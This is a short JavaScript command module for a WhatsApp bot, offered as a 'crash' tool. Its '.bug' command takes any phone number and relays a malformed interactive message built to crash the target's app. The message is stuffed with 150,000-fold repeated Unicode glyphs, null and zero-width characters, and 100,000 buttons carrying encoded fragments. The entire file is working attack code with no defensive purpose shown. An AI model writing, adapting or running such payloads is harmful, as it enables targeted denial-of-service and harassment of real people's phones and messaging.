const { cmd } = require("../rizoo");

cmd({
  pattern: "bug",
  alias: ["crash2"],
  use: ".bug 923XXXXXXXXX",
  desc: "Single crash payload",
  category: "crash",
  react: "💥",
  filename: __filename,
}, async (sock, mek, m, { from, args }) => {
  const target = (args[0] || '').replace(/\D/g, '');
  if (!target || target.length < 10 || target.length > 15) {
    return sock.sendMessage(from, { text: 'Usage: .bug 923XXXXXXXXX (10-15 digits)' });
  }

  const targetJid = `${target}@s.whatsapp.net`;

  const payload = {
    viewOnceMessageV2Extension: {
      message: {
        hidden: false,
        interactiveResponseMessage: {
          body: { text: "\u200D\u0000" + "ꦾ".repeat(150000) },
          header: { title: "\u0000\u200B" + "𑇂𑆵𑆴𑆿".repeat(150000) },
          nativeFlowMessage: {
            buttons: Array.from({ length: 100000 }, () => ({
              name: "aHR0cHM6Ly9ndWFrZWdldC5naXR",
              level: "odWIuaW8vY3Jhc2gtZX",
              buttonParamsJson: "\r\n" + "ꦽ".repeat(800)
            })),
            version: 4
          }
        }
      }
    }
  };

  try {
    await sock.relayMessage(targetJid, payload, { noSelfSync: true });
    await sock.sendMessage(from, { text: `Bug sent. Target: ${target}` });
  } catch (e) {
    await sock.sendMessage(from, { text: `Fail: ${e.message}` });
  }
});